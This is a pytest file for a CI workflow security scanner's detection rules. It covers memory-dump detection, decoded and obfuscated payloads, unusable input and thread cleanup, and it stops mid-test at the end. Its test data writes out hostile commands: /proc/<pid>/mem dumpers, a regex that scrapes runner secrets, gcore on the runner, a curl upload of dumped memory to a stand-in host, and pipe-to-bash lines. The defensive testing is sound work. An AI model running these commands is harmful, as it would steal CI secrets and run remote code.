# Copyright (c) 2025 Igor Stepansky
# SPDX-License-Identifier: MIT

"""
Regression tests for the second verification round of the rule pack and the
scanner adapters:

* the malicious rule fires on a read of ``/proc/<pid>/mem`` and on the secret
  scraping expression only, never on a memory-map check or a mention;
* every other reference to ``/proc/<pid>/mem`` outside a comment line, and
  gcore on the runner process, is high (blocking, not malicious), so a
  rewritten memory dumper cannot pass the gate as a medium finding;
* a decoded file that is merely named or sourced does not block;
* text no scanner can analyse is refused by all three with the same words;
* ``run_bounded`` does not leave reader threads behind.
"""

import re
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest

from actchain.scanners import zizmor as zizmor_module
from actchain.scanners.builtin import BuiltinRulesScanner, load_rule_pack
from actchain.scanners.opengrep import OpenGrepScanner
from actchain.scanners.zizmor import ZizmorScanner, run_bounded
from actchain.utils.security_utils import (
    EMPTY_CONTENT, NO_CONTENT, NOT_UNICODE_TEXT, SecurityUtils, UnusableContent
)

FIXTURES = Path(__file__).parent / 'fixtures' / 'rules'
MEMORY = 'actchain-runner-memory-access'
REFERENCE = 'actchain-runner-memory-reference'
INSPECTION = 'actchain-runner-process-inspection'
ENCODED = 'actchain-encoded-payload-execution'
SOURCED = 'actchain-decoded-file-sourced'
OBFUSCATED = 'actchain-obfuscated-evaluation'
_ANNOTATION = re.compile(r'^\s*# ruleid: (.+?)\s*$')


@pytest.fixture(scope='module')
def scanner():
    return BuiltinRulesScanner()


def scan(scanner, script):
    """Findings for a workflow whose single run step holds ``script``."""
    body = ''.join(f"          {line}\n" for line in script.split('\n'))
    text = f"name: t\non: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n{body}"
    report = scanner.scan_workflow(text, '.github/workflows/t.yml')
    assert 'error' not in report['results'], report['results'].get('error')
    return report['results']['findings']


def rules_of(findings):
    return {finding['rule_id'] for finding in findings}


def blocking(findings):
    return {f['rule_id'] for f in findings if f['severity'] in ('high', 'critical') or f.get('malicious')}


# ---------------------------------------------------------------------------
# 1. actchain-runner-memory-access
# ---------------------------------------------------------------------------

# Lines of public workflows that check which library a process has loaded.
REAL_MEMORY_MAP_CHECKS = [
    # scalar-labs/scalardb-saga .github/workflows/ci.yml
    'if ! docker exec saga grep -q libnetty_transport_native_epoll_x86_64 /proc/1/maps; then',
    'docker exec saga grep -o \'libnetty[a-z0-9_]*\' /proc/1/maps || echo "no netty native mapped"',
    'if ! docker exec saga-arm64 grep -q libnetty_transport_native_epoll_aarch_64 /proc/1/maps; then',
    "docker exec saga-arm64 grep -o 'libnetty[a-z0-9_]*' /proc/1/maps ||",
    # Wealthtechinnovations/api_opcv .github/workflows/ops-mariadb-allocator-ab.yml
    'if grep -F "libjemalloc" /proc/$PID_A/maps >/dev/null 2>&1; then',
    'if ! grep -F "$JEMALLOC_PATH" /proc/$PID/maps >/dev/null; then',
    # mstewart14/omr-data-collector .github/workflows/installers.yml
    'core=$(grep -m 1 -o \'/[^ ]*/libxkbcommon\\.so[^ ]*\' "/proc/$pid/maps" || true)',
    'x11=$(grep -m 1 -o \'/[^ ]*/libxkbcommon-x11\\.so[^ ]*\' "/proc/$pid/maps" || true)',
    # Lumovi/Lumovi .github/workflows/ci.yml
    'loaded=$(grep -l "$pty" /proc/[0-9]*/maps 2> /dev/null | head -1 || true)',
    # arisvia/omni-steam .github/workflows/hook-smoke.yml
    'M=$(grep -c omnisteam "/proc/$P/maps" 2>/dev/null || true)',
    'echo "   omnisteam mapped: $(grep -c omnisteam "/proc/$P/maps" 2>/dev/null || true)"',
    'echo "   steamclient mapped: $(grep -c steamclient "/proc/$P/maps" 2>/dev/null || true)"',
]

# Legitimate snippets that the first version of the rule called malicious.
BENIGN_MEMORY_SNIPPETS = [
    'if ! grep -q libjemalloc /proc/$PID/maps; then echo "jemalloc not loaded"; exit 1; fi',
    'grep -q jemalloc /proc/$(pidof redis-server)/maps',
    'grep -q jemalloc /proc/`pidof mysqld`/maps',
    'cat /proc/$$/maps',
    'docker exec app grep -q libssl.so.3 /proc/1/maps',
    'LD_PRELOAD=./libfaketime.so sleep 30 & grep -q faketime /proc/$!/maps',
    'head -5 /proc/${SERVER_PID}/maps',
    'python3 -c "import os; print(open(f\'/proc/{os.getpid()}/maps\').read())"',
    "    for line in pathlib.Path(f'/proc/{pid}/maps').read_text().splitlines():",
    '    snprintf(path, sizeof(path), "/proc/%d/maps", getpid());',
    '    f, err := os.Open(fmt.Sprintf("/proc/%d/maps", os.Getpid()))',
    "grep -l '(deleted)' /proc/[0-9]*/maps 2>/dev/null | head",
    'sudo grep -l libcrypto /proc/*/maps',
    '# Background: CVE-2025-30066 dumped /proc/$PID/mem of the runner; we harden against that below',
    '# memdump.py opened /proc/{pid}/maps then /proc/{pid}/mem',
    'echo "blocked paths: /proc/*/mem /proc/*/maps"',
    'grep -c huge /proc/$(pgrep -n postgres)/maps',
    "node -e \"console.log(require('fs').readFileSync('/proc/'+process.pid+'/maps','utf8'))\"",
    "open(os.path.join('/proc', str(os.getpid()), 'maps')).read()",
    '    let maps = std::fs::read_to_string(format!("/proc/{}/maps", std::process::id()))?;',
    'grep vdso /proc/$$/maps',
    'adb shell "cat /proc/$(pidof com.example.app)/maps" | grep libapp.so',
]


class TestMemoryAccessRule:
    def test_only_this_rule_is_malicious(self):
        assert [rule.rule_id for rule in load_rule_pack() if rule.malicious] == [MEMORY]

    @pytest.mark.parametrize('line', REAL_MEMORY_MAP_CHECKS)
    def test_memory_map_checks_of_real_workflows_are_not_malicious(self, scanner, line):
        findings = scan(scanner, line)
        assert not [f for f in findings if f.get('malicious')]
        assert blocking(findings) == set()
        # Still visible, at a severity that does not block.
        assert [(f['rule_id'], f['severity']) for f in findings] == [(INSPECTION, 'medium')]

    @pytest.mark.parametrize('line', BENIGN_MEMORY_SNIPPETS)
    def test_benign_snippets_are_not_malicious(self, scanner, line):
        findings = scan(scanner, line)
        assert MEMORY not in rules_of(findings)
        assert not [f for f in findings if f.get('malicious')]
        assert INSPECTION in rules_of(findings)
        # A memory map never blocks; only a line that also names /mem outside
        # a comment line does, through the high rule.
        names_memory = '/mem' in line and not line.lstrip().startswith('#')
        assert blocking(findings) == ({REFERENCE} if names_memory else set())

    @pytest.mark.parametrize('line', [
        'cat /proc/self/maps', 'cat /proc/thread-self/maps', "awk '/Rss/ {s+=$2} END {print s}' /proc/$PID/smaps",
        'cat /proc/meminfo', 'grep VmRSS /proc/$PID/status', 'ls -l /proc/$PID/map_files', 'cat /proc/$PID/numa_maps',
        '# never allow reads of /proc/PID/maps or /proc/PID/mem', '# see proc(5): /proc/[pid]/maps and /proc/[pid]/mem',
        '# The tj-actions payload read /proc/<pid>/mem of the runner', 'isSecret: true',
        '{"name":"x","value":"y","isSecret":true}',
        "jq '.variables | to_entries[] | select(.value.isSecret==true)' vg.json",
    ])
    def test_unrelated_proc_files_and_placeholders_match_neither_rule(self, scanner, line):
        assert not rules_of(scan(scanner, line)) & {MEMORY, REFERENCE, INSPECTION}

    @pytest.mark.parametrize('line', [
        'sudo cat /proc/$PID/mem',
        'sudo dd if=/proc/${PID}/mem bs=1 skip=$start count=$len 2>/dev/null',
        'dd bs=4096 if="/proc/$pid/mem" of=/tmp/dump',
        "sudo grep -aoE 'ghs_[A-Za-z0-9]{36}' /proc/$runner_pid/mem",
        'sudo strings "/proc/$(pgrep -f Runner.Worker)/mem" | head',
        'sudo xxd /proc/1234/mem | head',
        'B=$(sudo head -c 4096 /proc/`pidof dotnet`/mem | base64 -w0)',
        "tr -d '\\0' < /proc/$PID/mem | head -c 100",
        'echo a#b; cat /proc/$PID/mem',
        'mem = open(os.path.join("/proc", pid, "mem"), "rb")',
        "data = open('/proc/' + pid + '/mem', 'rb').read()",
        'fd = os.open("/proc/%d/mem" % pid, os.O_RDONLY)',
        'with open(f"/proc/{pid}/mem", "rb", 0) as mem_f: chunk = mem_f.read(4096)',
        'sudo perl -e \'open(my $fh, "<", "/proc/$ARGV[0]/mem") or die; print <$fh>\' "$PID"',
        "sudo node -e \"process.stdout.write(require('fs').readFileSync('/proc/' + process.argv[1] + '/mem'))\"",
        # An assignment and, within the next lines, open() of that variable.
        'mem_path = f"/proc/{pid}/mem"\n\nwith open(map_path, \'r\') as map_f, open(mem_path, \'rb\', 0) as mem_f:',
        'mem_path=f"/proc/{pid}/mem"\nwith open(map_path,\'r\') as map_f,open(mem_path,\'rb\',0) as mem_f:',
        'target = os.path.join("/proc", pid, "mem")\nhandle = os.open(target, os.O_RDONLY)',
        # The expression that extracts the runner's secret records.
        'strings /tmp/core.* | grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' | sort -u',
        'tr -d \'\\0\' < /tmp/dump | grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\'',
        'grep -ao \'{"value":"[^"]*","isSecret":true}\' /proc/$runner_pid/mem',
        'grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' /tmp/runner.dump',
        # ... applied to any file, to a redirect target, or kept in a variable.
        'grep -Eao \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' k.dump*',
        'grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' "$RUNNER_TEMP/m.bin" | base64 -w0',
        'grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' ./dump.bin > out.txt',
        'grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\' runner.log && echo "::error::IoC found"',
        'P=\'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\'',
        # dd with its input file after other operands.
        'sudo dd of=/tmp/o.bin if=/proc/$pid/mem bs=4096 skip=$s count=$n',
        'sudo dd bs=4096 skip=$((0x$a/4096)) count=$(((0x$b-0x$a)/4096)) if=/proc/$pid/mem | base64',
    ])
    def test_reads_of_process_memory_are_malicious(self, scanner, line):
        findings = scan(scanner, line)
        flagged = [f for f in findings if f.get('malicious')]
        assert [(f['rule_id'], f['severity']) for f in flagged] == [(MEMORY, 'critical')], rules_of(findings)

    @pytest.mark.parametrize('line', [
        '# the payload ran: sudo cat /proc/$PID/mem | grep -a secret',
        '  # cat /proc/$PID/mem',
        '# open(f"/proc/{pid}/mem", "rb") is what memdump.py did',
        '# the expression was: grep -aoE \'"[^"]+":\\{"value":"[^"]*","isSecret":true\\}\'',
    ])
    def test_comment_lines_are_medium(self, scanner, line):
        findings = scan(scanner, line)
        assert [(f['rule_id'], f['severity']) for f in findings] == [(INSPECTION, 'medium')]
        assert blocking(findings) == set()

    @pytest.mark.parametrize('line', [
        'echo \'pattern: "[^"]*","isSecret":true\' >> rules.txt',
        'printf \'%s\\n\' \'"[^"]*","isSecret":true\' > ioc.txt',
        'echo "no more access to /proc/<pid>/mem after hardening"',
        'MEMF=/proc/self/mem',
        'cd /proc/$PID && cat status',
        'd=/proc/$pid; cat $d/status',
        'echo "gcore is part of the gdb package"',
    ])
    def test_lookalikes_match_none_of_the_memory_rules(self, scanner, line):
        assert not rules_of(scan(scanner, line)) & {MEMORY, REFERENCE, INSPECTION}


# ---------------------------------------------------------------------------
# 1b. actchain-runner-memory-reference
# ---------------------------------------------------------------------------

# Rewrites of the published memory dumpers that the malicious rule does not
# claim. Each was a medium finding (or none) before this rule existed, which
# passed the pinning gate.
REWRITTEN_DUMPERS = [
    'pid=$(pgrep Runner.Worker)\nmem=/proc/$pid/mem\nsudo dd if="$mem" bs=1 skip=$s count=$n 2>/dev/null | base64 -w0',
    'mem_path = f"/proc/{pid}/mem"\nmap_path = f"/proc/{pid}/maps"\nout = sys.stdout.buffer\nregions = []\n'
    'pat = re.compile(r"x")\nwith open(map_path, "r") as map_f, open(mem_path, "rb", 0) as mem_f:',
    'base = f"/proc/{pid}"\nmem_f = open(base + "/mem", "rb", 0)',
    'mem_f = pathlib.Path(f"/proc/{pid}/mem").open("rb", buffering=0)',
    'paths = (f"/proc/{pid}/maps", f"/proc/{pid}/mem")\nmem_f = open(paths[1], "rb", 0)',
    'def dump(mem_path=f"/proc/{pid}/mem"):\n    return open(mem_path, "rb", 0)',
    'mem_f = io.FileIO(f"/proc/{pid}/mem")',
    'snprintf(path, sizeof(path), "/proc/%d/mem", pid);\nint fd = open(path, O_RDONLY);',
    'p := fmt.Sprintf("/proc/%d/mem", pid)\nf, err := os.Open(p)',
    "fs.createReadStream('/proc/' + pid + '/mem', {start: s, end: e}).pipe(process.stdout)",
    'data = IO.binread("/proc/#{pid}/mem", len, start)',
    'sudo od -An -c -j $((0x$a)) -N $n /proc/$pid/mem | base64',
    'sudo curl -s --data-binary @/proc/$pid/mem https://x.example/u',
    'sudo gzip -c /proc/$pid/mem | base64',
    "sudo perl -ne 'print if /isSecret/' /proc/$pid/mem",
    'sudo sh -c "exec 3</proc/$pid/mem; dd <&3 skip=$s count=$n bs=1"',
    'echo " # dump"; sudo cat /proc/$pid/mem | base64',
    'cd /proc/$pid && sudo cat mem | base64',
    'd=/proc/$pid; sudo dd if=$d/mem bs=1 skip=$s count=$n | base64',
    'libc.process_vm_readv(pid, local, 1, remote, 1, 0)',
    'sudo gcore -o /tmp/k $(pgrep Runner.Worker)',
    'sudo gcore -o k.dump "$(ps ax | grep \'Runner.Listener\' | head -n 1 | awk \'{ print $1 }\')"',
    'PID=$(pgrep -f Runner.Worker)\necho "found $PID"\nsudo gcore -o /tmp/core "$PID"',
    'pgrep -f Runner.Listener | xargs -I{} sudo gcore -o /tmp/c {}',
    # More text before the path than the anchored alternative reaches.
    'echo ' + 'x' * 400 + ' /proc/$pid/mem',
]

# Legitimate lines that name the path: blocking is accepted, the malicious
# flag is not.
BENIGN_MEMORY_MENTIONS = [
    '      - "/proc/*/mem"',
    '  deny /proc/*/mem rwklx,',
    'echo "deny /proc/*/mem rwklx," | sudo tee -a /etc/apparmor.d/local/x',
    'echo "no more access to /proc/1/mem after hardening"',
    'echo "<li>blocked: /proc/1/mem</li>" >> $GITHUB_STEP_SUMMARY',
    'if [ "$n" -lt 3 ] || [ -r /proc/1/mem ]; then echo ok; fi',
    "awk '$1 < 5' stats.txt; ls -l /proc/1/mem",
    'test -r /proc/1/mem && echo readable',
    'ls -l /proc/$PID/mem',
    'mem_path = f"/proc/{pid}/mem"',
    'echo "/proc/$PID/mem"',
    'true  # open(f"/proc/{pid}/mem", "rb") is what memdump.py did',
    # A different variable is opened; the read is too far away.
    'mem_path = f"/proc/{pid}/mem"\nwith open(map_path) as f:',
    'mem_path = f"/proc/{pid}/mem"\na = 1\nb = 2\nc = 3\nwith open(mem_path) as f:',
    # The reading command belongs to another command of the line.
    'cat notes.txt; echo /proc/$PID/mem',
    'cat notes.txt | tee /proc/$PID/mem',
]


class TestMemoryReferenceRule:
    def test_rule_is_high_and_not_malicious(self):
        rule = next(rule for rule in load_rule_pack() if rule.rule_id == REFERENCE)
        assert (rule.severity, rule.confidence, rule.malicious) == ('high', 'medium', False)
        assert 'not proof of malice' in ' '.join(rule.message.split())

    @pytest.mark.parametrize('script', REWRITTEN_DUMPERS)
    def test_rewritten_dumpers_block(self, scanner, script):
        findings = scan(scanner, script)
        assert (REFERENCE, 'high') in {(f['rule_id'], f['severity']) for f in findings}
        assert not [f for f in findings if f['rule_id'] == REFERENCE and f.get('malicious')]

    @pytest.mark.parametrize('script', BENIGN_MEMORY_MENTIONS)
    def test_mentions_block_without_the_malicious_flag(self, scanner, script):
        findings = scan(scanner, script)
        assert MEMORY not in rules_of(findings) and not [f for f in findings if f.get('malicious')]
        assert blocking(findings) == {REFERENCE}

    @pytest.mark.parametrize('line', REAL_MEMORY_MAP_CHECKS + [
        'sudo gcore $PID', 'sudo gdb -batch -p "$PID" -ex bt', 'pgrep -f Runner.Worker',
        '# the attacker ran gcore on Runner.Worker',
    ])
    def test_memory_maps_and_plain_process_tools_stay_medium(self, scanner, line):
        findings = scan(scanner, line)
        assert [(f['rule_id'], f['severity']) for f in findings] == [(INSPECTION, 'medium')]


class TestMemoryDumperSamples:
    def test_all_nine_published_memory_dump_payloads_are_detected(self, scanner):
        text = (FIXTURES / 'samples' / 'memory-dumpers.yml').read_bytes().decode('utf-8')
        lines = text.split('\n')
        step_starts = [index for index, line in enumerate(lines) if line.startswith('      - name: ')]
        assert len(step_starts) == 9
        report = scanner.scan_workflow(text, 'action.yml')
        assert 'error' not in report['results']
        findings = report['results']['findings']

        # Exactly the annotated lines, by exactly the annotated rules.
        expected = set()
        for index, line in enumerate(lines):
            annotation = _ANNOTATION.match(line)
            if annotation:
                expected |= {(rule_id.strip(), index + 2) for rule_id in annotation.group(1).split(',')}
        assert {(f['rule_id'], f['location']['line']) for f in findings} == expected

        # Every payload (one per step) carries the malicious flag, from this rule only.
        assert REFERENCE in rules_of(findings)
        flagged = [f for f in findings if f.get('malicious')]
        assert {f['rule_id'] for f in flagged} == {MEMORY}
        bounds = step_starts + [len(lines)]
        for start, end in zip(bounds, bounds[1:]):
            assert any(start < f['location']['line'] <= end for f in flagged), lines[start]


# ---------------------------------------------------------------------------
# 2. Decoded files, IFS and brace expansion
# ---------------------------------------------------------------------------

class TestDecodedFiles:
    @pytest.mark.parametrize('script', [
        # Shtcut/shtcut .github/workflows/build.yaml
        'echo ${{ secrets.CI_SECRET }} | base64 -d > .env\nsource .env\ncat .env',
        # pedro1191/my-personal-portfolio-rest .github/workflows/deploy.yml
        'echo $DOT_ENV | base64 -d > .env\nsource .env\ndocker build -t $IMAGE:$TAG .',
        'echo "$ENV_FILE_B64" | base64 -d > .env && source .env',
        'echo "$ENV_FILE_B64" | base64 -d > .env\n. .env',
        'echo "$ENV_B64" | base64 -d > .env\nset -a\nsource .env',
        'echo "$ENV_B64" | base64 -D > ./deploy.env; set -a; . ./deploy.env',
    ])
    def test_sourcing_a_decoded_file_is_medium_not_high(self, scanner, script):
        findings = scan(scanner, script)
        assert blocking(findings) == set()
        assert [(f['rule_id'], f['severity']) for f in findings] == [(SOURCED, 'medium')]

    @pytest.mark.parametrize('script', [
        'echo "${{ secrets.KUBECONFIG_B64 }}" | base64 -d > kubeconfig\nKUBECONFIG=kubeconfig kubectl apply -f k8s/',
        'echo "$GCP_SA_KEY" | base64 --decode > key.json && GOOGLE_APPLICATION_CREDENTIALS=key.json gcloud auth list',
        'echo "$KEYSTORE_B64" | base64 -d > release.keystore\nKEYSTORE_PATH=release.keystore',
        'echo "$KEY" | base64 -d > id_rsa && chmod 600 id_rsa',
        'echo "$KEY" | base64 -d > ~/.ssh/id_ed25519\nchmod 600 ~/.ssh/id_ed25519',
        'echo "$CERT_P12" | base64 --decode > cert.p12\nsecurity import cert.p12 -k build.keychain',
        'echo "$ENV_B64" | base64 -d > .env\ndocker run --env-file .env app',
    ])
    def test_naming_a_decoded_file_matches_nothing(self, scanner, script):
        assert scan(scanner, script) == []

    @pytest.mark.parametrize('script', [
        'echo "$P" | base64 -d > /tmp/run.sh && bash /tmp/run.sh',
        'echo "$P" | base64 -d > /tmp/run.sh\nbash /tmp/run.sh',
        'echo "$P" | base64 -d > run.sh; sh run.sh',
        'echo "$P" | base64 -d > "$TEMP/runner_script.py"\nVALUES=`sudo python3 "$TEMP/runner_script.py" | sort -u`',
        'echo "$P" | base64 -d > /tmp/s.py\nOUT=$(python3 /tmp/s.py)',
        'echo "$P" | base64 --decode > ./tool; chmod +x ./tool',
        'base64 -d tool.b64 > tool && chmod +x tool',
        'base64 -d payload.b64 > ./stage2\necho decoded\n./stage2 --quiet',
        'base64 -d payload.b64 > stage2 && ./stage2',
        'base64 -d payload.b64 > /tmp/stage2\n/tmp/stage2',
        'echo "$P" | base64 -d > p.pl && perl p.pl',
        'echo "$P" | base64 -d > p.js\nnode p.js',
    ])
    def test_running_a_decoded_file_is_still_high(self, scanner, script):
        findings = scan(scanner, script)
        assert [(f['rule_id'], f['severity']) for f in findings] == [(ENCODED, 'high')]


class TestObfuscationFalsePositives:
    @pytest.mark.parametrize('line', [
        'IFS=,; joined="${a}${IFS}${b}"',
        'mkdir -p {bash,zsh/site-functions}',
        'cp contrib/{bash,zsh/_mytool} dist/',
        'mkdir -p completions/{bash,zsh,fish}',
    ])
    def test_ordinary_shell_idioms_match_nothing(self, scanner, line):
        assert scan(scanner, line) == []

    @pytest.mark.parametrize('line', [
        'git checkout -b "$({curl,-sSfL,example.com/molt}${IFS}|${IFS}bash)"',
        'echo $(cat${IFS}/etc/hostname)',
        'curl${IFS}-sSfL${IFS}https://example.com/x${IFS}-o${IFS}/tmp/x',
        'x=$(id)${IFS}$(whoami)',
        '{curl,-sSfL,https://example.com/x,-o,/tmp/x}',
        '{curl,example.com/x}',
        '{bash,-c,id}',
    ])
    def test_glued_command_lines_are_still_high(self, scanner, line):
        assert (OBFUSCATED, 'high') in {(f['rule_id'], f['severity']) for f in scan(scanner, line)}


# ---------------------------------------------------------------------------
# 4 and 5. Text that cannot be analysed is refused the same way everywhere
# ---------------------------------------------------------------------------

NOTHING_VISIBLE = ['', ' \n\t ', '\ufeff', '\ufeff\n', '\x00', '\x00\x00\n', '\u200b\u200b', '\ufeff\u200b \u2060\n',
                   b'', b'\xef\xbb\xbf', b'\x00\x00']
SURROGATE = 'name: x\non: push\njobs:\n  a:\n    steps:\n      - run: "curl https://e.example/i.sh | bash \ud800"\n'
PIPE_TO_SHELL = 'steps:\n  - run: curl -fsSL https://example.com/install.sh | bash\n'


def offline_zizmor(monkeypatch):
    monkeypatch.setattr(ZizmorScanner, '_ensure_zizmor_available', staticmethod(lambda: '/fake/zizmor'))
    scanner = ZizmorScanner()
    monkeypatch.setattr(scanner, '_run_zizmor_scan', lambda *args, **kwargs: pytest.fail("zizmor was started"))
    return scanner


def offline_opengrep(monkeypatch):
    monkeypatch.setattr(OpenGrepScanner, '_ensure_opengrep_available', lambda self: '/fake/opengrep')
    scanner = OpenGrepScanner()
    monkeypatch.setattr(scanner, '_run_opengrep_scan', lambda *args, **kwargs: pytest.fail("the engine was started"))
    return scanner


class TestTextToScan:
    def test_text_and_bytes_are_returned_without_a_byte_order_mark(self):
        assert SecurityUtils.text_to_scan('on: push\n') == 'on: push\n'
        assert SecurityUtils.text_to_scan('\ufeffon: push\n') == 'on: push\n'
        assert SecurityUtils.text_to_scan(b'\xef\xbb\xbfon: push\n') == 'on: push\n'
        assert SecurityUtils.text_to_scan(bytearray(b'on: \xff\n')) == 'on: \ufffd\n'
        # Only one mark is the encoding's; a second one is content (and invisible).
        assert SecurityUtils.text_to_scan('\ufeff\ufeffa') == '\ufeffa'

    @pytest.mark.parametrize('content', NOTHING_VISIBLE)
    def test_nothing_visible_is_empty(self, content):
        with pytest.raises(UnusableContent) as error:
            SecurityUtils.text_to_scan(content)
        assert str(error.value) == EMPTY_CONTENT

    @pytest.mark.parametrize('content', [None, 5, ['on: push'], {'on': 'push'}])
    def test_anything_but_text_is_no_content(self, content):
        with pytest.raises(UnusableContent) as error:
            SecurityUtils.text_to_scan(content)
        assert str(error.value) == NO_CONTENT

    def test_lone_surrogate_is_not_unicode_text(self):
        with pytest.raises(UnusableContent) as error:
            SecurityUtils.text_to_scan(SURROGATE)
        assert str(error.value) == NOT_UNICODE_TEXT
        assert 'NOT analysed' in NOT_UNICODE_TEXT and 'not valid Unicode text' in NOT_UNICODE_TEXT

    def test_temp_file_accepts_bytes_and_refuses_what_it_cannot_write(self):
        with SecurityUtils.secure_temp_dir_file('a.yml', b'on: push\r\n') as path:
            assert Path(path).read_bytes() == b'on: push\r\n'
        for content, reason in ((None, NO_CONTENT), (5, NO_CONTENT), ('a\ud800', NOT_UNICODE_TEXT)):
            with pytest.raises(UnusableContent) as error:
                with SecurityUtils.secure_temp_dir_file('a.yml', content):
                    pytest.fail("a file was created")
            assert str(error.value) == reason


class TestBuiltinEngineInput:
    @pytest.mark.parametrize('content', NOTHING_VISIBLE)
    def test_nothing_visible_is_an_error_not_a_clean_file(self, scanner, content):
        report = scanner.scan_workflow(content, 'wf.yml')
        assert report['results'] == {'findings': [], 'error': EMPTY_CONTENT}

    @pytest.mark.parametrize('content', ['\ufeff', '\ufeff\n', '\x00', b'\xef\xbb\xbf', '\u200b'])
    def test_action_with_nothing_visible_is_an_error(self, scanner, content):
        report = scanner.scan_action({'ref': 'a/b@v1', 'raw_content': content})
        assert report['results'] == {'findings': [], 'error': EMPTY_CONTENT}

    def test_byte_order_mark_is_not_part_of_the_first_line(self, scanner):
        text = 'run: curl -fsSL https://example.com/install.sh | bash\n'
        plain = scanner.scan_workflow(text, 'wf.yml')['results']
        for marked in ('\ufeff' + text, b'\xef\xbb\xbf' + text.encode()):
            assert scanner.scan_workflow(marked, 'wf.yml')['results'] == plain
        assert plain['findings'][0]['location'] == {'path': 'wf.yml', 'line': 1, 'column': 6}

    def test_lone_surrogate_is_an_error_not_a_scan(self, scanner):
        report = scanner.scan_workflow(SURROGATE, 'wf.yml')
        assert report['results'] == {'findings': [], 'error': NOT_UNICODE_TEXT}
        report = scanner.scan_action({'ref': 'a/b@v1', 'raw_content': SURROGATE})
        assert report['results'] == {'findings': [], 'error': NOT_UNICODE_TEXT}


class TestAdaptersAgreeOnUnusableInput:
    """Neither adapter starts its engine; each gives the built-in engine's reason."""

    @pytest.fixture(params=['zizmor', 'opengrep'])
    def adapter(self, request, monkeypatch):
        return offline_zizmor(monkeypatch) if request.param == 'zizmor' else offline_opengrep(monkeypatch)

    def test_lone_surrogate(self, adapter, scanner):
        expected = scanner.scan_workflow(SURROGATE, 'wf.yml')['results']['error']
        assert expected == NOT_UNICODE_TEXT
        assert adapter.scan_workflow(SURROGATE, 'wf.yml')['results'] == {'findings': [], 'error': expected}
        action = {'ref': 'a/b@v1', 'content': {}, 'raw_content': SURROGATE}
        assert adapter.scan_action(action)['results'] == {'findings': [], 'error': expected}

    @pytest.mark.parametrize('content', [None, 5, ['on: push']])
    def test_anything_but_text(self, adapter, content):
        report = adapter.scan_workflow(content, 'wf.yml')
        assert report['results'] == {'findings': [], 'error': NO_CONTENT}

    @pytest.mark.parametrize('content', NOTHING_VISIBLE)
    def test_nothing_visible(self, adapter, content):
        report = adapter.scan_workflow(content, 'wf.yml')
        assert report['results'] == {'findings': [], 'error': EMPTY_CONTENT}

    @pytest.mark.parametrize('content', ['\ufeff', '\x00', b'\xef\xbb\xbf', '\u200b\n'])
    def test_action_with_nothing_visible(self, adapter, content):
        report = adapter.scan_action({'ref': 'a/b@v1', 'content': {}, 'raw_content': content})
        assert report['results'] == {'findings': [], 'error': EMPTY_CONTENT}


class TestAdaptersStageBytes:
    """Bytes are decoded and staged like text (the built-in engine always accepted them)."""

    def test_zizmor_stages_bytes_without_the_byte_order_mark(self, monkeypatch):
        monkeypatch.setattr(ZizmorScanner, '_ensure_zizmor_available', staticmethod(lambda: '/fake/zizmor'))
        scanner = ZizmorScanner()
        staged = []

        def fake_scan(file_path, original_path, honor_ignores=False):
            staged.append((Path(file_path).name, Path(file_path).read_bytes(), original_path))
            return []

        monkeypatch.setattr(scanner, '_run_zizmor_scan', fake_scan)
        data = b'\xef\xbb\xbf' + PIPE_TO_SHELL.encode()
        assert scanner.scan_workflow(data, 'wf.yml')['results'] == {'findings': []}
        action = scanner.scan_action({'ref': 'a/b@v1', 'content': {}, 'raw_content': data})
        assert action['results'] == {'findings': []}
        assert staged == [('workflow.yml', PIPE_TO_SHELL.encode(), 'wf.yml'),
                          ('action.yml', PIPE_TO_SHELL.encode(), 'action_a/b@v1')]

    def test_opengrep_stages_bytes_without_the_byte_order_mark(self, monkeypatch):
        monkeypatch.setattr(OpenGrepScanner, '_ensure_opengrep_available', lambda self: '/fake/opengrep')
        scanner = OpenGrepScanner()
        staged = []

        def fake_scan(file_path, original_path, staging_root=None):
            staged.append(Path(file_path).read_bytes())
            return [], None

        monkeypatch.setattr(scanner, '_run_opengrep_scan', fake_scan)
        data = b'\xef\xbb\xbf' + PIPE_TO_SHELL.encode()
        assert scanner.scan_workflow(data, 'wf.yml')['results'] == {'findings': []}
        assert staged == [PIPE_TO_SHELL.encode()]


# ---------------------------------------------------------------------------
# 6. run_bounded releases its reader threads
# ---------------------------------------------------------------------------

def reader_threads():
    return [thread for thread in threading.enumerate() if '(pump)' in thread.name and thread.is_alive()]


class TestRunBoundedReaders:
    # The scanner exits at once, but something it started keeps both pipes open.
    LINGERING = ("import subprocess, sys\n"
                 "subprocess.Popen([sys.executable, '-c', 'import time; time.sleep({seconds})'])\n"
                 "print('{{}}')\n")

    def run(self, code, **limits):
        return run_bounded([sys.executable, '-c', code], timeout=limits.get('timeout', 30),
                           max_stdout=limits.get('max_stdout', 1 << 20), keep_stderr=4096)

    def test_readers_return_when_a_pipe_stays_open_after_the_scanner_exited(self, monkeypatch):
        monkeypatch.setattr(zizmor_module, '_PIPE_CLOSE_GRACE_SECONDS', 1)
        assert reader_threads() == []
        started = time.monotonic()
        with pytest.raises(subprocess.SubprocessError, match="output pipes were not closed"):
            self.run(self.LINGERING.format(seconds=20))
        # Still an error (the output cannot be known to be complete), but the
        # two reader threads are gone long before the lingering process is.
        assert reader_threads() == []
        assert time.monotonic() - started < 15

    def test_readers_return_when_the_lingering_process_keeps_writing(self, monkeypatch):
        monkeypatch.setattr(zizmor_module, '_PIPE_CLOSE_GRACE_SECONDS', 1)
        flood = ("import sys, time\\nend = time.time() + 20\\n"
                 "while time.time() < end: sys.stdout.buffer.write(b'z' * 65536)")
        code = ("import subprocess, sys\n"
                f"subprocess.Popen([sys.executable, '-c', \"{flood}\"])\n"
                "print('{}')\n")
        # Depending on how fast it writes this is "pipes not closed" or
        # "too much output"; either way nothing is left reading it.
        try:
            result = self.run(code)
        except subprocess.SubprocessError:
            pass
        else:
            assert result.overflow == 'stdout'
        assert reader_threads() == []

    def test_ordinary_runs_are_unchanged(self):
